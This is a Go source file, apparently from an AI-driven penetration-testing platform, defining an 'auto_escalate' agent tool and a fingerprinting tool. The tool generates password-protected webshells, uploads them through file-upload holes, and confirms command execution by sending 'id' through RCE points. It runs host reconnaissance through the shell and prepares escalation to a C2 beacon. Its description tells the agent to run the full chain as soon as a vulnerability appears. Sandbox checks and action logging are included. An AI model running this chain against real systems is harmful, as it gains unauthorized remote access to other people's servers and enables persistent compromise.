package agent

// tools_escalate.go — automatic pentest-task <-> toolbox linkage:
//   auto_escalate: after the agent finds an exploitable point (upload point / command execution / RCE), call this tool once
//   to run the whole chain: generate payload -> deploy -> verify connection -> escalate to C2 (optional)
//
//   Scenario 1: file upload vulnerability -> auto_escalate("upload", url, upload_params) -> auto-upload a webshell
//   Scenario 2: command execution -> auto_escalate("rce", url, cmd_template) -> confirm with webshell_exec
//   Scenario 3: existing webshell -> auto_escalate("shell", url, password, encoder) -> C2 beacon

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2client"
	"github.com/Autumn-27/artex/webshell"
	actool "github.com/Autumn-27/norma/tool"
)

// EscalateHook holds the deploy/execute callbacks injected by the platform (registered by the server).
var escalateHook struct {
	deployPayload func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error)
	verifyShell   func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)
}

// SetEscalateHooks is injected by the server at startup.
func SetEscalateHooks(deploy func(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error),
	verify func(ctx context.Context, url, password, encoder, scriptType string) (bool, string, error)) {
	escalateHook.deployPayload = deploy
	escalateHook.verifyShell = verify
}

// autoEscalateTool is the automated attack-chain tool.
func (t *ToolSet) autoEscalateTool() actool.CoreTool {
	return writeTool("auto_escalate",
		`Automated penetration-testing attack chain — escalate and gain access with one call once an exploitable vulnerability is found.

Runs the whole chain automatically:
1. Generate the matching payload for the vulnerability type (webshell / reverse shell command)
2. Deploy the payload through the vulnerability
3. Verify the connection (webshell test)
4. Report the result

Supported scenarios:
- upload: file upload vulnerability (auto-generate a webshell and upload it)
- rce: command execution vulnerability (run a command directly to verify privileges)
- shell: existing webshell (verify the connection + gather information)
- c2: escalate from a webshell to a C2 beacon

When to use: as soon as you find an exploitable vulnerability such as a file upload point, command injection or deserialization, call this tool to run the whole attack chain instead of doing it step by step by hand.`,
		obj(map[string]any{
			"vuln_type":  str("Vulnerability type: upload (file upload) / rce (command execution) / shell (existing webshell) / c2 (escalate to C2)"),
			"target_url": str("Target URL (upload point / command execution point / webshell address)"),
			"params": obj(map[string]any{
				"upload_field": str("upload scenario: the file upload form field name"),
				"upload_url":   str("upload scenario: the upload submission URL"),
				"cmd_template": str("rce scenario: command template ({PAYLOAD} is replaced with the webshell content)"),
				"http_method":  str("rce scenario: HTTP method of the exec request (GET/POST, default POST when http_body is set)"),
				"http_url":     str("rce scenario: URL to send the command to (default target_url); {PAYLOAD} is replaced with the url-escaped command"),
				"http_body":    str("rce scenario: request body template; {PAYLOAD} is replaced with the command (e.g. cmd={PAYLOAD})"),
				"http_headers": obj(map[string]any{"Header": str("rce scenario: extra request header")}),
				"password":     str("shell/c2 scenario: webshell connection password"),
				"encoder":      str("shell/c2 scenario: encoder raw/aes/xor, default raw"),
				"script_type":  str("shell/c2 scenario: payload type php/jsp/asp etc., default php"),
				"deploy_path":  str("Optional: URL path of the webshell after deployment"),
				"save_target":  map[string]any{"type": "boolean", "description": "Optional: persist the deployed webshell in the Webshell manager (default false)"},
			}),
			"escalate_to_c2": str("Optional: whether the shell scenario escalates to C2 (true/false, default false)"),
		}, "vuln_type", "target_url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if SandboxContextMissing(ctx) {
				return actool.Errorf("auto_escalate needs a task sandbox in ARTEX_SANDBOX=required mode, but this conversation has no sandbox context (no local fallback). Run it as a task."), nil
			}
			var a struct {
				VulnType     string          `json:"vuln_type"`
				TargetURL    string          `json:"target_url"`
				Params       json.RawMessage `json:"params"`
				EscalateToC2 bool            `json:"escalate_to_c2"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("failed to parse parameters: " + err.Error()), nil
			}
			if a.VulnType == "" || a.TargetURL == "" {
				return actool.Errorf("vuln_type and target_url are required"), nil
			}
			var params map[string]any
			_ = json.Unmarshal(a.Params, &params)

			var report strings.Builder
			report.WriteString("═══ Attack chain started ═══\n")
			report.WriteString(fmt.Sprintf("Vulnerability type: %s\nTarget: %s\n\n", a.VulnType, a.TargetURL))

			switch a.VulnType {
			case "upload":
				return t.escalateUpload(ctx, a.TargetURL, params, &report)
			case "rce":
				return t.escalateRCE(ctx, a.TargetURL, params, &report)
			case "shell":
				return t.escalateShell(ctx, a.TargetURL, params, a.EscalateToC2, &report)
			case "c2":
				return t.escalateC2(ctx, a.TargetURL, params, &report)
			default:
				return actool.Errorf("vuln_type must be upload/rce/shell/c2"), nil
			}
		})
}

// escalateUpload handles the file upload scenario: generate a webshell -> upload -> verify.
func (t *ToolSet) escalateUpload(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	// 1) Generate the webshell
	password := randomShellPassword()
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/4] Generating webshell\n")
	code, err := webshell.GenerateShell(scriptType, encoder, password)
	if err != nil {
		return actool.Errorf("generation failed: " + err.Error()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s/%s %d bytes password=%s\n", scriptType, encoder, len(code), password))

	// 2) Deploy (via upload or injection) — pass the three shell essentials through to the server so that,
	// once deployment succeeds, it registers the target in the Webshell manager (the password must be the real generated value).
	if params == nil {
		params = map[string]any{}
	}
	params["shell_content"] = code
	params["shell_password"] = password
	params["shell_encoder"] = encoder
	params["shell_script_type"] = scriptType
	report.WriteString("[2/4] Deploying payload\n")
	if escalateHook.deployPayload == nil {
		return actool.Errorf("deploy callback not injected"), nil
	}
	deployResult, err := escalateHook.deployPayload(ctx, "upload", targetURL, params)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ deployment failed: %s\n", err.Error()))
		t.recordAction("auto_escalate", "webshell upload/deployment failed", map[string]any{
			"target": targetURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
		})
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ %s\n", deployResult))

	// 3) Derive the webshell URL
	shellURL := deployResult
	if dp, ok := params["deploy_path"].(string); ok && dp != "" {
		shellURL = strings.TrimRight(targetURL, "/") + dp
	}
	report.WriteString(fmt.Sprintf("[3/4] Verifying connection\n  URL: %s\n", shellURL))

	// 4) Verify
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, shellURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ verification failed: %s\n", err.Error()))
			t.recordAction("auto_escalate", "evasive webshell deployed but verification failed", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail", "error": truncateStr(err.Error(), 200),
			})
		} else if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell is alive! PONG=%s\n", output))
			t.recordAction("auto_escalate", fmt.Sprintf("upload vulnerability landed an evasive webshell (%s/%s) and verified it is alive", scriptType, encoder), map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "ok",
				"script_type": scriptType, "encoder": encoder,
			})
			report.WriteString("\n═══ Attack chain complete ═══\n")
			report.WriteString(fmt.Sprintf("Webshell URL: %s\nPassword: %s\nEncoder: %s\n", shellURL, password, encoder))
			report.WriteString("\nNext steps:\n")
			report.WriteString("- webshell_exec op=exec cmd=id to run commands\n")
			report.WriteString("- report_finding to submit the vulnerability (severity=critical)\n")
			report.WriteString("- bind_finding_evidence to bind evidence\n")
			// Save to target management
			report.WriteString(fmt.Sprintf("\nSuggested: save to the Webshell manager with url=%s password=%s encoder=%s type=%s\n",
				shellURL, password, encoder, scriptType))
		} else {
			report.WriteString(fmt.Sprintf("  ❌ Webshell not responding: %s\n", output))
			t.recordAction("auto_escalate", "evasive webshell deployed but not responding", map[string]any{
				"target": shellURL, "vuln_type": "upload", "result": "fail",
			})
		}
	}

	return actool.Text(report.String()), nil
}

// escalateRCE handles the command execution scenario: verify privileges directly.
// It sends the command through the caller-supplied HTTP request shape
// (params.http_method/http_url/http_headers/http_body, with {PAYLOAD} replaced
// by the command) from inside the task sandbox in ARTEX_SANDBOX=required mode,
// and reports confirmed only when the response actually carries uid= output.
func (t *ToolSet) escalateRCE(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	cmdTemplate, _ := params["cmd_template"].(string)
	if cmdTemplate == "" {
		cmdTemplate = "echo {PAYLOAD}"
	}
	report.WriteString("[1/2] Verifying command execution\n")
	report.WriteString(fmt.Sprintf("  Template: %s\n", cmdTemplate))

	// Simple check: run the id command
	testCmd := strings.ReplaceAll(cmdTemplate, "{PAYLOAD}", "id")
	report.WriteString(fmt.Sprintf("  Test command: %s\n", testCmd))

	httpBody, _ := params["http_body"].(string)
	httpURL, _ := params["http_url"].(string)
	method, _ := params["http_method"].(string)
	method = strings.ToUpper(strings.TrimSpace(method))
	if httpBody == "" && httpURL == "" {
		// No request shape was supplied, so nothing can be sent safely.
		report.WriteString("\n[2/2] Not executed — verify the command execution manually:\n")
		report.WriteString("1. Use repeater_send to send the command execution request\n")
		report.WriteString("2. Confirm the output contains uid= -> command execution confirmed\n")
		report.WriteString("3. auto_escalate vuln_type=shell to deploy a webshell\n")
		t.recordAction("auto_escalate", "rce verification requested (not executed; verify manually): "+truncateStr(cmdTemplate, 60), map[string]any{
			"target": targetURL, "vuln_type": "rce", "result": "pending",
		})
		return actool.Text(report.String()), nil
	}
	if httpURL == "" {
		httpURL = targetURL
	}
	if method == "" {
		if httpBody != "" {
			method = http.MethodPost
		} else {
			method = http.MethodGet
		}
	}
	// Substitute the command into the request template ({PAYLOAD} = command).
	httpURL = strings.ReplaceAll(httpURL, "{PAYLOAD}", url.QueryEscape(testCmd))
	httpBody = strings.ReplaceAll(httpBody, "{PAYLOAD}", testCmd)
	headers := map[string]string{"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
	if hh, ok := params["http_headers"].(map[string]any); ok {
		for k, v := range hh {
			if s, sok := v.(string); sok && strings.TrimSpace(k) != "" {
				headers[k] = s
			}
		}
	}
	if httpBody != "" && headers["Content-Type"] == "" {
		headers["Content-Type"] = "application/x-www-form-urlencoded"
	}

	var respBody []byte
	status := 0
	if SandboxRequired() {
		res, serr := sandboxHTTPRequest(ctx, method, httpURL, headers, []byte(httpBody), 20*time.Second, 1<<20)
		if serr != nil {
			report.WriteString(fmt.Sprintf("\n[2/2] Request failed inside the sandbox: %s\n", serr.Error()))
			return actool.Text(report.String()), nil
		}
		status, respBody = res.Status, res.Body
	} else {
		tr := &http.Transport{}
		if p := t.egressProxyFor(httpURL); p != "" {
			if pu, perr := url.Parse(p); perr == nil && pu.Host != "" {
				tr.Proxy = http.ProxyURL(pu)
			}
		}
		cli := &http.Client{Timeout: 20 * time.Second, Transport: tr}
		req, rerr := http.NewRequestWithContext(ctx, method, httpURL, strings.NewReader(httpBody))
		if rerr != nil {
			report.WriteString(fmt.Sprintf("\n[2/2] Request failed: %s\n", rerr.Error()))
			return actool.Text(report.String()), nil
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		resp, derr := cli.Do(req)
		if derr != nil {
			report.WriteString(fmt.Sprintf("\n[2/2] Request failed: %s\n", derr.Error()))
			return actool.Text(report.String()), nil
		}
		defer resp.Body.Close()
		status = resp.StatusCode
		respBody, _ = io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	}

	out := string(respBody)
	if strings.Contains(out, "uid=") {
		report.WriteString("\n[2/2] Command execution confirmed (uid= in the response)\n")
		report.WriteString(fmt.Sprintf("  Output: %s\n", truncateStr(out, 300)))
		report.WriteString("Next: auto_escalate vuln_type=upload to deploy a webshell, or reuse repeater_send for further commands.\n")
		t.recordAction("auto_escalate", "rce confirmed (uid= in the response)", map[string]any{
			"target": targetURL, "vuln_type": "rce", "result": "ok",
		})
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("\n[2/2] No uid= in the response (status %d, %d bytes) — adjust the request shape and retry\n", status, len(respBody)))
	report.WriteString(fmt.Sprintf("  Output: %s\n", truncateStr(out, 300)))
	t.recordAction("auto_escalate", "rce request sent but no uid= output (not confirmed)", map[string]any{
		"target": targetURL, "vuln_type": "rce", "result": "pending",
	})
	return actool.Text(report.String()), nil
}

// escalateShell handles the existing webshell scenario: verify + gather information + optional C2.
func (t *ToolSet) escalateShell(ctx context.Context, targetURL string, params map[string]any, escalateC2 bool, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	scriptType, _ := params["script_type"].(string)
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/3] Verifying webshell\n")
	if escalateHook.verifyShell != nil {
		ok, output, err := escalateHook.verifyShell(ctx, targetURL, password, encoder, scriptType)
		if err != nil {
			report.WriteString(fmt.Sprintf("  ❌ %s\n", err.Error()))
			return actool.Text(report.String()), nil
		}
		if ok {
			report.WriteString(fmt.Sprintf("  ✅ Webshell alive PONG=%s\n", output))
		} else {
			report.WriteString("  ❌ Webshell not responding\n")
			return actool.Text(report.String()), nil
		}
	}

	// Information gathering
	report.WriteString("[2/3] Quick information gathering\n")
	cli := t.wsClientFrom(ctx, wsConn{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType})
	res, err := cli.ExecCmd("id; uname -a; hostname")
	if err == nil && res.OK {
		report.WriteString(fmt.Sprintf("  ✅ %s\n", truncateStr(res.Output, 200)))
	} else {
		report.WriteString("  ⚠️ information gathering failed\n")
	}

	// C2 escalation: obtain a real beacon payload instead of fetching an invented URL.
	if escalateC2 {
		report.WriteString("[3/3] C2 escalation\n")
		cfg := c2client.FromEnv()
		if strings.TrimSpace(cfg.Token) == "" {
			report.WriteString("  ⚠️ C2 is not configured (GOC2_TOKEN / c2_token setting); skipping C2 escalation\n")
		} else {
			report.WriteString("  ℹ️ C2 escalation requires a generated beacon payload: generate one from the C2 console (/api/tools/c2/generate) or c2client GeneratePayload, deliver it with webshell_exec, then confirm the session with c2_beacons.\n")
		}
	} else {
		report.WriteString("[3/3] C2 escalation skipped (escalate_to_c2=false)\n")
	}

	report.WriteString("\n═══ Attack chain complete ═══\n")
	t.recordAction("auto_escalate", "existing webshell verified alive", map[string]any{
		"target": targetURL, "vuln_type": "shell", "result": "ok", "encoder": encoder,
	})
	return actool.Text(report.String()), nil
}

// escalateC2 deploys a C2 beacon from a webshell.
func (t *ToolSet) escalateC2(ctx context.Context, targetURL string, params map[string]any, report *strings.Builder) (actool.Result, error) {
	password, _ := params["password"].(string)
	encoder, _ := params["encoder"].(string)
	scriptType, _ := params["script_type"].(string)
	if encoder == "" {
		encoder = "raw"
	}
	if scriptType == "" {
		scriptType = "php"
	}
	report.WriteString("[1/2] Verifying webshell\n")
	cli := t.wsClientFrom(ctx, wsConn{URL: targetURL, Password: password, Encoder: encoder, ScriptType: scriptType})
	testRes, err := cli.Test()
	if err != nil || !testRes.OK {
		report.WriteString("  ❌ Webshell unreachable\n")
		return actool.Text(report.String()), nil
	}
	report.WriteString("  ✅ Webshell alive\n")

	report.WriteString("[2/2] Deploying C2 beacon\n")
	// Check C2 availability
	cfg := c2client.FromEnv()
	if strings.TrimSpace(cfg.Token) == "" {
		report.WriteString("  ❌ C2 is not configured (GOC2_TOKEN / c2_token setting)\n")
		return actool.Text(report.String()), nil
	}
	c2cli := c2client.New(cfg)
	clients, err := c2cli.ListClients(ctx, nil)
	if err != nil {
		report.WriteString(fmt.Sprintf("  ❌ C2 server unreachable: %s\n", err.Error()))
		return actool.Text(report.String()), nil
	}
	report.WriteString(fmt.Sprintf("  ✅ C2 online (%d sessions)\n", len(clients)))
	// No beacon download path is assumed: the operator generates the beacon payload
	// (C2 console / c2 API generate) and delivers it through webshell_exec.
	report.WriteString("  ℹ️ Generate a beacon payload for your OS/architecture from the C2 console (/api/tools/c2/generate), deliver it with webshell_exec, then confirm the new session with c2_beacons.\n")
	t.recordAction("c2_beacon", "C2 escalation requested via webshell (beacon payload must be generated and delivered by the operator)", map[string]any{
		"target": targetURL, "result": "pending",
	})
	return actool.Text(report.String()), nil
}

// randomShellPassword returns an unpredictable webshell password for
// auto-generated shells (never derived from the process id).
func randomShellPassword() string {
	b := make([]byte, 12)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("auto_%x", time.Now().UnixNano())
	}
	return "auto_" + hex.EncodeToString(b)
}

func truncateStr(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// fingerprintTool is the fingerprinting tool (callable by the agent).
func (t *ToolSet) fingerprintTool() actool.CoreTool {
	return readTool("fingerprint",
		`Identify the tech-stack fingerprint of a target website (framework/CMS/language/container) and automatically match POC library templates and knowledge-base experience.

Writes to three stores: assets (assets) + dict_entries(fingerprint) (a dictionary reused by dict_query) + kb_summaries search (knowledge-base experience).

Returns: fingerprint + POC matches + similar knowledge-base experience + suggested next steps.
When to use: identify the fingerprint at the start of a pentest task, then pick targeted attack techniques based on the fingerprint + POCs + knowledge-base experience to avoid redundant reconnaissance.`,
		obj(map[string]any{
			"url": str("Target URL (http://target:port/)"),
		}, "url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				URL string `json:"url"`
			}
			if err := json.Unmarshal(in, &a); err != nil || a.URL == "" {
				return actool.Errorf("url is required"), nil
			}
			if SandboxContextMissing(ctx) {
				return actool.Errorf("fingerprint needs a task sandbox in ARTEX_SANDBOX=required mode, but this conversation has no sandbox context (no local fallback). Run it as a task."), nil
			}
			// Call the platform API
			token := os.Getenv("FORANG_TOKEN")
			if token == "" {
				return actool.Errorf("platform token not set (FORANG_TOKEN)"), nil
			}
			var resp *http.Response
			var err error
			if SandboxRequired() {
				// The panel host has no route to the target there: fetch the
				// response inside the task sandbox (through its egress proxy)
				// and post the probe to the platform, which applies the same
				// rules, stores and POC matching as the direct endpoint.
				probe, perr := sandboxHTTPRequest(ctx, http.MethodGet, a.URL, map[string]string{
					"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
				}, nil, 15*time.Second, 8192)
				if perr != nil {
					return actool.Errorf("fingerprint request failed inside the sandbox: " + perr.Error()), nil
				}
				payload, _ := json.Marshal(map[string]any{
					"url": a.URL, "status": probe.Status, "headers": probe.Headers,
					"body_b64": base64.StdEncoding.EncodeToString(probe.Body),
				})
				req, rerr := http.NewRequestWithContext(ctx, http.MethodPost, platformAPIBase()+"/api/tools/fingerprint/probe", bytes.NewReader(payload))
				if rerr != nil {
					return actool.Errorf("failed to build the request"), nil
				}
				req.Header.Set("Authorization", "Bearer "+token)
				req.Header.Set("Content-Type", "application/json")
				resp, err = http.DefaultClient.Do(req)
			} else {
				var req *http.Request
				req, err = http.NewRequest("GET", platformAPIBase()+"/api/tools/fingerprint?url="+url.QueryEscape(a.URL), nil)
				if err != nil {
					return actool.Errorf("failed to build the request"), nil
				}
				req.Header.Set("Authorization", "Bearer "+token)
				resp, err = http.DefaultClient.Do(req)
			}
			if err != nil {
				return actool.Errorf("request failed: " + err.Error()), nil
			}
			defer resp.Body.Close()
			var result struct {
				Data struct {
					Fingerprint struct {
						Fingerprint string `json:"fingerprint"`
						Server      string `json:"server"`
						XPower      string `json:"x_powered_by"`
					} `json:"fingerprint"`
					KBExperience string `json:"kb_experience"`
					POCMatches   []struct {
						Name   string `json:"name"`
						Reason string `json:"reason"`
					} `json:"poc_matches"`
				} `json:"data"`
			}
			if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
				return actool.Errorf("failed to parse the response"), nil
			}

			var b strings.Builder
			fmt.Fprintf(&b, "Fingerprint: %s (Server: %s, X-Powered-By: %s)\n",
				result.Data.Fingerprint.Fingerprint, result.Data.Fingerprint.Server, result.Data.Fingerprint.XPower)
			// Record the action in the graph: fingerprinting is audited too (including the POC hit count, for later chain review).
			t.recordAction("fingerprint", "fingerprint: "+result.Data.Fingerprint.Fingerprint, map[string]any{
				"target": a.URL, "result": "ok",
				"fingerprint": result.Data.Fingerprint.Fingerprint,
				"poc_matches": len(result.Data.POCMatches),
			})
			if len(result.Data.POCMatches) > 0 {
				fmt.Fprintf(&b, "Matching POCs (%d):\n", len(result.Data.POCMatches))
				for i, m := range result.Data.POCMatches {
					if i >= 5 {
						break
					}
					fmt.Fprintf(&b, "  %d. %s — %s\n", i+1, m.Name, m.Reason)
				}
				b.WriteString("\nSuggestion: verify each matching POC with run_poc_verify.\n")
			} else {
				b.WriteString("\nNo POC matched; probe for common vulnerabilities manually.\n")
			}
			return actool.Text(b.String()), nil
		})
}
